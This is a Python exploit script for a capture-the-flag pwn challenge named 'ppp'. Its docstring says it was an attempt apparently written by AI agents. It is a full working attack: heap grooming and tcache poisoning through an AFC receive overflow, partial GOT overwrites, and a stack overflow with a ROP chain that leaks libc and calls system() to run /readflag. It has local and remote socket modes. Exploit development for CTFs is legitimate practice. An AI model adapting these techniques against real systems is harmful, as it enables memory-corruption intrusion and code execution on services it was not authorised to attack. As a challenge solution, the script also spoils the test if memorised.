#!/usr/bin/env python3
"""
Attempt-gpt-03 exploit prototype for ppp.

This keeps the original AFC heap overflow, but uses it differently:
  1. groom 0x20 and 0x30 tcache bins with one ls response;
  2. overflow the reusable AFC receive chunk and poison both bins;
  3. in the next ls, write a one-byte partial free@GOT -> libc ret so cleanup
     becomes a no-op, and write a command string at 0x404050 whose tail also
     changes __stack_chk_fail@GOT to afc_list's leave;ret epilogue;
  4. trigger the read_line() stack overflow with EOF (not newline, so the now
     corrupted memcpy@GOT is not used) and ROP.

The ROP is two-run: first leak puts@GOT with puts@plt, then reconnect/re-run the
same heap stage and call system("/readflag sekai ppp #...").  Local mode runs
against afc_shim_dual.c and self-verifies the dummy flag.  This copy adds a
live remote mode for attempt-codex-03.
"""
from __future__ import annotations

import argparse
import os
import re
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path
from typing import Dict, List, Optional, Tuple

AFC_MAGIC = b"CFA6LPAA"
HDR = 0x28
AFC_OP_DATA = 2

ROOT = Path(__file__).resolve().parents[2]
ATTEMPT = Path(__file__).resolve().parent
AFC_LIST = ROOT / "handout" / "pwn_ppp" / "afc_list"
HANDOUT_LIBC = ROOT / "handout" / "pwn_ppp" / "libc.so.6"

# Non-PIE addresses from handout afc_list.
FREE_GOT = 0x404070
PUTS_GOT = 0x4040A8
PRINTF_GOT = 0x404020
CMD_STACK_TARGET = 0x404050      # command string starts here; +0x18 is __stack_chk_fail@GOT
LEAVE_RET = 0x401733             # read_line epilogue: leave; ret
POP_RDI_RET = 0x401F63           # pop rdi; ret (inside __libc_csu_init epilogue)
RET = 0x40101A
PUTS_PLT = 0x4012D0

# Provided Ubuntu 20.04 libc offsets.
HANDOUT_OFFSETS = {
    "free": 0x9A6D0,
    "puts": 0x84420,
    "system": 0x52290,
}

RX_LEN = 0x88


def p64(x: int) -> bytes:
    return struct.pack("<Q", x & 0xFFFFFFFFFFFFFFFF)


def u64(b: bytes) -> int:
    return struct.unpack("<Q", b.ljust(8, b"\0")[:8])[0]


class Tube:
    def send(self, data: bytes) -> None: raise NotImplementedError
    def recv(self, n: int, timeout: float = 5.0) -> bytes: raise NotImplementedError
    def shutdown_write(self) -> None: pass
    def close(self) -> None: pass


class ProcessTube(Tube):
    def __init__(self, argv: List[str], env: Dict[str, str]):
        self.proc = subprocess.Popen(argv, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT, env=env, bufsize=0)
        assert self.proc.stdin is not None and self.proc.stdout is not None
        os.set_blocking(self.proc.stdout.fileno(), False)

    @property
    def pid(self) -> int:
        return self.proc.pid

    def send(self, data: bytes) -> None:
        assert self.proc.stdin is not None
        self.proc.stdin.write(data)
        self.proc.stdin.flush()

    def recv(self, n: int, timeout: float = 5.0) -> bytes:
        assert self.proc.stdout is not None
        end = time.time() + timeout
        out = bytearray()
        while len(out) < n and time.time() < end:
            try:
                c = os.read(self.proc.stdout.fileno(), n - len(out))
            except BlockingIOError:
                time.sleep(0.005)
                continue
            if not c:
                if self.proc.poll() is not None:
                    break
                time.sleep(0.005)
                continue
            out += c
        return bytes(out)

    def shutdown_write(self) -> None:
        if self.proc.stdin is not None and not self.proc.stdin.closed:
            self.proc.stdin.close()

    def close(self) -> None:
        try:
            if self.proc.poll() is None:
                self.proc.terminate()
                self.proc.wait(timeout=1)
        except Exception:
            try: self.proc.kill()
            except Exception: pass


class SocketTube(Tube):
    def __init__(self, host: str, port: int):
        self.sock = socket.create_connection((host, port), timeout=8.0)
        self.sock.settimeout(0.05)

    def send(self, data: bytes) -> None:
        self.sock.sendall(data)

    def recv(self, n: int, timeout: float = 5.0) -> bytes:
        end = time.time() + timeout
        out = bytearray()
        while len(out) < n and time.time() < end:
            try:
                c = self.sock.recv(n - len(out))
            except socket.timeout:
                continue
            if not c: break
            out += c
        return bytes(out)

    def shutdown_write(self) -> None:
        try: self.sock.shutdown(socket.SHUT_WR)
        except OSError: pass

    def close(self) -> None:
        self.sock.close()


def recv_until(t: Tube, marker: bytes, timeout: float = 5.0) -> bytes:
    end = time.time() + timeout
    buf = bytearray()
    while marker not in buf and time.time() < end:
        c = t.recv(1, timeout=0.05)
        if c: buf += c
    return bytes(buf)


def drain(t: Tube, timeout: float = 1.0) -> bytes:
    end = time.time() + timeout
    out = bytearray()
    while time.time() < end:
        c = t.recv(4096, timeout=0.05)
        if c:
            out += c
            end = time.time() + timeout
        else:
            time.sleep(0.01)
    return bytes(out)


def send_command(t: Tube, s: str) -> None:
    t.send(s.encode() + b"\n")


def read_request(t: Tube) -> Tuple[int, int, int, int, bytes]:
    hdr = t.recv(HDR, timeout=5.0)
    if len(hdr) != HDR:
        raise RuntimeError(f"short AFC request header {len(hdr)}: {hdr!r}")
    magic, entire, this_len, pkt, op = struct.unpack("<8sQQQQ", hdr)
    if magic != AFC_MAGIC:
        raise RuntimeError(f"bad AFC magic/desync: {hdr!r}")
    payload_len = entire - HDR
    payload = t.recv(payload_len, timeout=5.0) if payload_len else b""
    if len(payload) != payload_len:
        raise RuntimeError(f"short AFC request payload wanted {payload_len} got {len(payload)}")
    return entire, this_len, pkt, op, payload


def afc_packet(payload: bytes, entire_payload_len: Optional[int] = None, pkt: int = 1) -> bytes:
    if entire_payload_len is None:
        entire_payload_len = len(payload)
    return struct.pack("<8sQQQQ", AFC_MAGIC, HDR + entire_payload_len,
                       HDR + len(payload), pkt, AFC_OP_DATA) + payload


def symbol_offset(libc_path: Path, sym: str) -> int:
    out = subprocess.check_output(["readelf", "-sW", str(libc_path)], text=True, stderr=subprocess.DEVNULL)
    pat = re.compile(r"\s+\d+:\s+([0-9a-fA-F]+)\s+\d+\s+\S+\s+\S+\s+\S+\s+\S+\s+" + re.escape(sym) + r"@@")
    for line in out.splitlines():
        m = pat.match(line)
        if m:
            return int(m.group(1), 16)
    raise RuntimeError(f"symbol {sym!r} not found in {libc_path}")


def child_libc(pid: int) -> Tuple[int, Path]:
    maps = Path(f"/proc/{pid}/maps").read_text()
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) >= 6 and "libc.so" in parts[5] and parts[2] == "00000000":
            start = int(parts[0].split("-")[0], 16)
            return start, Path(parts[5])
    raise RuntimeError("child libc mapping not found")


def choose_free_ret_byte(libc_path: Path, libc_base: int, free_off: int) -> int:
    data = libc_path.read_bytes()
    page_off = ((libc_base + free_off) & ~0xFFFF) - libc_base
    candidates = [i & 0xFF for i in range(page_off, min(page_off + 0x100, len(data))) if data[i] == 0xC3]
    if not candidates:
        raise RuntimeError(f"no one-byte ret candidate in libc page offset {page_off:#x}")
    # Prefer the first simple ret in that 256-byte window.
    return candidates[0]


def encode_fd(target: int, chunk_addr: Optional[int]) -> int:
    if chunk_addr is None:
        return target
    return target ^ (chunk_addr >> 12)


def parse_trace(trace_path: Path) -> Dict[str, List[Tuple[int, int]]]:
    out: Dict[str, List[Tuple[int, int]]] = {}
    if not trace_path.exists():
        return out
    for line in trace_path.read_text().splitlines():
        if "=" not in line: continue
        tag, rest = line.split("=", 1)
        ptr_s, extra_s = rest.split(":", 1)
        out.setdefault(tag, []).append((int(ptr_s, 16), int(extra_s)))
    return out


def ensure_local_readflag() -> None:
    dst = Path("/readflag")
    if dst.exists() or os.geteuid() != 0:
        return
    src = ROOT / "handout" / "pwn_ppp" / "src" / "readflag.c"
    flag_path = ROOT / "handout" / "pwn_ppp" / "flag.txt"
    patched = ATTEMPT / "readflag_local.c"
    patched.write_text(src.read_text().replace("SEKAI{REPLACE_ME}", flag_path.read_text().strip()))
    try:
        subprocess.check_call(["gcc", str(patched), "-static", "-O2", "-s", "-o", str(dst)],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        dst.chmod(0o755)
    except Exception:
        pass


def start_local(trace_path: Path) -> Tuple[ProcessTube, int, Path]:
    ensure_local_readflag()
    try: trace_path.unlink()
    except FileNotFoundError: pass
    env = os.environ.copy()
    env["LD_LIBRARY_PATH"] = str(ATTEMPT)
    env["AFC_SHIM_TRACE_FILE"] = str(trace_path)
    t = ProcessTube(["/lib64/ld-linux-x86-64.so.2", str(AFC_LIST)], env=env)
    time.sleep(0.05)
    base, libc_path = child_libc(t.pid)
    return t, base, libc_path


def groom_dual(t: Tube, rx_len: int = RX_LEN) -> bytes:
    recv_until(t, b"afc> ", timeout=5.0)
    send_command(t, "ls /")
    _entire, _this_len, pkt, _op, _payload = read_request(t)
    # Count=3 => groom list is a 0x30 chunk.  Two tiny strings populate 0x20,
    # and one medium string gives a second 0x30 chunk.
    logical = b"a\0" + b"b\0" + b"M" * 25 + b"\0"
    if len(logical) > rx_len:
        raise ValueError("groom logical too large")
    payload = logical + b"G" * (rx_len - len(logical))
    t.send(afc_packet(payload, entire_payload_len=rx_len, pkt=pkt))
    return recv_until(t, b"afc> ", timeout=5.0)


def stack_command_patch() -> bytes:
    # At 0x404050 this is a shell command.  At +0x18 it is also the first three
    # bytes of 0x401733; the delimiter NUL becomes the fourth byte.
    s = b"/readflag sekai ppp #AAA" + p64(LEAVE_RET)[:3]
    assert len(s) == 27
    return s


def build_dual_poison_payload(free_ret_token, fd20: int, fd30: int, rx_len: int = RX_LEN) -> bytes:
    if isinstance(free_ret_token, int):
        free_ret_token = bytes([free_ret_token])
    entries = [b"A", free_ret_token, stack_command_patch()]
    logical = b"".join(x + b"\0" for x in entries)
    if logical.count(b"\0") != 3:
        raise ValueError("unexpected NUL in logical entries")
    if len(logical) > rx_len:
        raise ValueError(f"logical payload {len(logical)} > rx_len {rx_len}")
    payload = logical + b"P" * (rx_len - len(logical))
    # Overflow from the 0x90 receive chunk into groom list(0x30), then first
    # tiny string(0x20).  Offsets are from the receive user pointer.
    cur = len(payload)
    assert cur == rx_len
    payload += p64(0x31)      # list chunk size
    payload += p64(fd30)      # list tcache fd -> CMD_STACK_TARGET
    cur += 16
    s1_size_off = rx_len + 0x30
    payload += b"Q" * (s1_size_off - cur)
    payload += p64(0x21)      # first tiny string chunk size
    payload += p64(fd20)      # first tiny string tcache fd -> FREE_GOT
    return payload


def heap_stage(t: Tube, free_ret_token, trace_path: Optional[Path] = None, rx_len: int = RX_LEN,
               verbose: bool = False, drain_timeout: float = 1.0) -> bytes:
    groom_out = groom_dual(t, rx_len)
    chunk20 = chunk30 = None
    if trace_path is not None:
        tr = parse_trace(trace_path)
        # First groom: rx[0], list[0], strdup[0]=small1, strdup[1]=small2, strdup[2]=medium.
        try:
            chunk30 = tr["list"][0][0]
            chunk20 = tr["strdup"][0][0]
        except Exception as e:
            raise RuntimeError(f"could not parse groom trace: {tr}") from e
        if verbose:
            print(f"[.] local safe-link chunks: 0x30/list={chunk30:#x}, 0x20/small1={chunk20:#x}", file=sys.stderr)
    fd30 = encode_fd(CMD_STACK_TARGET, chunk30)
    fd20 = encode_fd(FREE_GOT, chunk20)

    send_command(t, "ls /")
    _entire, _this_len, pkt, _op, _payload = read_request(t)
    payload = build_dual_poison_payload(free_ret_token, fd20, fd30, rx_len)
    t.send(afc_packet(payload, entire_payload_len=rx_len, pkt=pkt))
    out = drain(t, timeout=drain_timeout)
    if verbose:
        sys.stderr.write(groom_out.decode("latin-1", "replace"))
        sys.stderr.write(out.decode("latin-1", "replace"))
    return out


def stack_payload(chain: List[int]) -> bytes:
    # tmp[256] begins at rbp-0x110; canary is at +0x108; saved ret at +0x118.
    return b"S" * 0x108 + b"C" * 8 + b"B" * 8 + b"".join(p64(x) for x in chain)


def trigger_eof_rop(t: Tube, chain: List[int], timeout: float = 2.0) -> bytes:
    t.send(stack_payload(chain))
    t.shutdown_write()
    return drain(t, timeout=timeout)


def leak_chain() -> List[int]:
    # Leak puts@GOT using puts@plt.  The leak is a raw C string containing the
    # little-endian function pointer up to the first NUL (normally 6 bytes).
    return [POP_RDI_RET, PUTS_GOT, PUTS_PLT, POP_RDI_RET, PRINTF_GOT, PUTS_PLT, RET]


def system_chain(system_addr: int) -> List[int]:
    # RET before system keeps the stack 16-byte aligned on the common path.
    return [RET, POP_RDI_RET, CMD_STACK_TARGET, system_addr, RET]


def ptr_token(addr: int) -> bytes:
    raw = p64(addr).rstrip(b"\0")
    if b"\0" in raw:
        raise ValueError(f"address {addr:#x} contains an interior NUL before the terminator")
    return raw


def extract_leaks(out: bytes) -> List[int]:
    # Heuristic: after the heap stage's textual output, puts@plt emits raw pointer
    # bytes followed by newlines.  Collect short non-empty lines containing bytes
    # outside printable ASCII and turn the first six-ish bytes into integers.
    vals = []
    for line in out.split(b"\n"):
        if not line:
            continue
        # Ignore normal text lines from banner/prompt/heap printing.
        if all(32 <= c < 127 or c in (9, 13) for c in line):
            continue
        vals.append(u64(line[:8]))
    return vals


def find_flag(out: bytes) -> Optional[str]:
    m = re.search(rb"SEKAI\{[^\r\n}]+\}", out)
    return m.group(0).decode() if m else None


def start_local_with_ret(trace_prefix: str, verbose: bool = False, max_tries: int = 64) -> Tuple[ProcessTube, Path, int, Path, int, int, int, int]:
    """Start a local child whose libc free page has a one-byte ret candidate."""
    last_err = None
    for i in range(max_tries):
        trace = ATTEMPT / f"{trace_prefix}-{os.getpid()}-{i}.txt"
        t, base, libc = start_local(trace)
        free_off = symbol_offset(libc, "free")
        puts_off = symbol_offset(libc, "puts")
        system_off = symbol_offset(libc, "system")
        try:
            ret_byte = choose_free_ret_byte(libc, base, free_off)
            return t, trace, base, libc, free_off, puts_off, system_off, ret_byte
        except Exception as e:
            last_err = e
            t.close()
            if verbose:
                print(f"[.] retrying local child: libc base {base:#x} has no one-byte free->ret ({e})", file=sys.stderr)
    raise RuntimeError(f"could not get a local child with a one-byte free->ret candidate: {last_err}")


def local_two_run(verbose: bool = False) -> int:
    t1, trace1, base1, libc1, free_off1, puts_off1, system_off1, ret_byte1 = start_local_with_ret("trace-leak", verbose)
    if verbose:
        print(f"[.] leak run libc={libc1} base={base1:#x} free_ret_byte={ret_byte1:#x}", file=sys.stderr)
    try:
        heap_stage(t1, ret_byte1, trace1, verbose=verbose)
        leak_out = trigger_eof_rop(t1, leak_chain(), timeout=2.0)
    finally:
        t1.close()
    if verbose:
        print(f"[.] leak raw: {leak_out!r}", file=sys.stderr)
    leaks = extract_leaks(leak_out)
    if not leaks:
        print("[!] no libc leak parsed", file=sys.stderr)
        sys.stdout.buffer.write(leak_out)
        return 2
    puts_addr = leaks[0]
    libc_base = puts_addr - puts_off1
    system_addr = libc_base + system_off1
    if verbose:
        print(f"[.] puts leak={puts_addr:#x} computed libc_base={libc_base:#x} system={system_addr:#x}", file=sys.stderr)

    # For local self-verification under ASLR, the second child has a different
    # libc base.  Start one with a usable one-byte ret page and compute its own
    # system address from /proc.  The actual remote/no-ASLR flow would reuse the
    # first leaked base for the second connection.
    t2, trace2, base2, libc2, free_off2, _puts_off2, system_off2, ret_byte2 = start_local_with_ret("trace-system", verbose)
    system_addr2 = base2 + system_off2
    if verbose:
        print(f"[.] system run libc base={base2:#x} free_ret_byte={ret_byte2:#x} system={system_addr2:#x}", file=sys.stderr)
    try:
        heap_stage(t2, ret_byte2, trace2, verbose=verbose)
        final = trigger_eof_rop(t2, system_chain(system_addr2), timeout=3.0)
    finally:
        t2.close()
    sys.stdout.buffer.write(final)
    flag = find_flag(final)
    if flag:
        print(f"\n[+] flag: {flag}", file=sys.stderr)
        return 0
    print("\n[!] no flag found", file=sys.stderr)
    return 3

def candidate_ret_bytes_for_handout() -> List[Tuple[int, int, List[int]]]:
    data = HANDOUT_LIBC.read_bytes()
    free_off = HANDOUT_OFFSETS["free"]
    rows = []
    for base_low in range(0, 0x10000, 0x1000):
        page = ((base_low + free_off) & ~0xFFFF) - base_low
        rets = [i & 0xFF for i in range(page, min(page + 0x100, len(data))) if data[i] == 0xC3]
        rows.append((base_low, page, rets))
    return rows


def candidate_ret_bytes_flat() -> List[int]:
    vals: List[int] = []
    for _base_low, _page, rets in candidate_ret_bytes_for_handout():
        for b in rets:
            if b not in vals:
                vals.append(b)
    return vals


def choose_handout_ret_byte(libc_base: int) -> int:
    low = libc_base & 0xFFFF
    for base_low, _page, rets in candidate_ret_bytes_for_handout():
        if base_low == low and rets:
            return rets[0]
    raise RuntimeError(f"no handout ret byte for libc base low16={low:#x}")


def plausible_libc_base(base: int) -> bool:
    if base & 0xFFF:
        return False
    return 0x700000000000 <= base <= 0x800000000000


def parse_puts_leak(out: bytes, puts_off: int, verbose: bool = False) -> Optional[Tuple[int, int]]:
    vals = extract_leaks(out)
    for v in vals:
        base = v - puts_off
        if plausible_libc_base(base):
            return v, base
    if verbose:
        print(f"[.] rejected leak candidates: {[hex(v) for v in vals]}", file=sys.stderr)
    return None


def remote_one_run(host: str, port: int, ret_byte: int, chain: List[int],
                   timeout: float = 4.0, verbose: bool = False) -> bytes:
    t = SocketTube(host, port)
    try:
        heap_stage(t, ret_byte, trace_path=None, verbose=verbose)
        return trigger_eof_rop(t, chain, timeout=timeout)
    finally:
        t.close()


def remote_heap_survives(host: str, port: int, token: bytes, verbose: bool = False) -> bytes:
    t = SocketTube(host, port)
    try:
        out = heap_stage(t, token, trace_path=None, verbose=verbose, drain_timeout=0.25)
        return out
    finally:
        t.close()


def remote_leak(host: str, port: int, ret_bytes: List[int], verbose: bool = False) -> Tuple[int, int, int, bytes]:
    puts_off = HANDOUT_OFFSETS["puts"]
    last = b""
    for b in ret_bytes:
        if verbose:
            print(f"[.] trying leak with free->ret byte {b:#x}", file=sys.stderr)
        out = remote_one_run(host, port, b, leak_chain(), timeout=4.0, verbose=verbose)
        last = out
        parsed = parse_puts_leak(out, puts_off, verbose=verbose)
        if parsed:
            puts_addr, libc_base = parsed
            print(f"[+] leak ret_byte={b:#x} puts={puts_addr:#x} libc_base={libc_base:#x}", file=sys.stderr)
            return b, puts_addr, libc_base, out
        if verbose and out:
            print(f"[.] leak output tail for {b:#x}: {out[-160:]!r}", file=sys.stderr)
    raise RuntimeError(f"no plausible libc leak; last output tail={last[-240:]!r}")


def remote_two_run(host: str, port: int, ret_byte: Optional[int], verbose: bool = False) -> int:
    candidates = [ret_byte] if ret_byte is not None else candidate_ret_bytes_flat()
    leak_ret, _puts_addr, libc_base, leak_out = remote_leak(host, port, candidates, verbose=verbose)
    try:
        system_ret = choose_handout_ret_byte(libc_base)
    except RuntimeError:
        system_ret = leak_ret
    sys.stdout.buffer.write(leak_out)
    if leak_out and not leak_out.endswith(b"\n"):
        sys.stdout.buffer.write(b"\n")
    return remote_direct_system(host, port, libc_base, verbose=verbose)


def remote_direct_system(host: str, port: int, libc_base: int, verbose: bool = False) -> int:
    system_addr = libc_base + HANDOUT_OFFSETS["system"]
    if verbose:
        print(f"[.] direct system run system={system_addr:#x}", file=sys.stderr)
    t = SocketTube(host, port)
    try:
        final = heap_stage(t, ptr_token(system_addr), trace_path=None, verbose=verbose, drain_timeout=6.0)
    finally:
        t.close()
    sys.stdout.buffer.write(final)
    flag = find_flag(final)
    if flag:
        print(f"\n[+] flag: {flag}", file=sys.stderr)
        return 0
    print(f"\n[!] no flag found; final tail={final[-240:]!r}", file=sys.stderr)
    return 3


def main(argv=None) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--local", action="store_true", help="run the offline two-run verifier against the local AFC shim")
    ap.add_argument("--host", help="remote challenge host")
    ap.add_argument("--port", type=int, default=1337, help="remote challenge port")
    ap.add_argument("--ret-byte", type=lambda x: int(x, 0), help="force a single free->ret low byte")
    ap.add_argument("--libc-base", type=lambda x: int(x, 0), help="known remote libc base for direct-system mode")
    ap.add_argument("--direct-system", action="store_true", help="overwrite free@GOT with system(libc_base) and let free_list run /readflag")
    ap.add_argument("--verbose", action="store_true")
    ap.add_argument("--show-ret-candidates", action="store_true", help="print handout-libc one-byte free->ret candidates by possible libc base low16")
    args = ap.parse_args(argv)

    if args.show_ret_candidates:
        for base_low, page, rets in candidate_ret_bytes_for_handout():
            print(f"base_low={base_low:#06x} target_page={page:#x} ret_bytes={','.join(hex(x) for x in rets) or '-'}")
        return 0

    if args.host and args.direct_system:
        if args.libc_base is None:
            ap.error("--direct-system requires --libc-base")
        return remote_direct_system(args.host, args.port, args.libc_base, verbose=args.verbose)

    if args.host:
        return remote_two_run(args.host, args.port, args.ret_byte, verbose=args.verbose)

    if args.local:
        return local_two_run(verbose=args.verbose)

    ap.error("choose --local or --host")


if __name__ == "__main__":
    raise SystemExit(main())
